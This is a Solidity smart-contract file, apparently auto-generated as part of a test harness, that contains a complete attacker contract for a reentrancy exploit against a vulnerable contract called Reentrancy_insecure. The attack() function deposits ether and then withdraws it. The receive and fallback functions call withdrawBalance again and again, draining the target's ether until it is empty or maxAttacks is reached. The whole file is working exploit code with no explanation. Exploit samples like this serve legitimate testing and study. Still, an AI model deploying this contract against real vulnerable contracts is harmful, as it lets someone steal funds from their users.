// SPDX-License-Identifier: MIT
// Auto-generated Attacker for Reentrancy_insecure
// Pattern: standard
pragma solidity ^0.8.20;

interface IReentrancy_insecure {
    function deposit() external payable;
    function withdrawBalance() external;
}

contract Reentrancy_insecure_Attacker {
    IReentrancy_insecure public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrancy_insecure(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.deposit{value: amount}();
    }

    function triggerAttack() external {
        target.withdrawBalance();
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.deposit{value: msg.value}();
        target.withdrawBalance();
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }
}
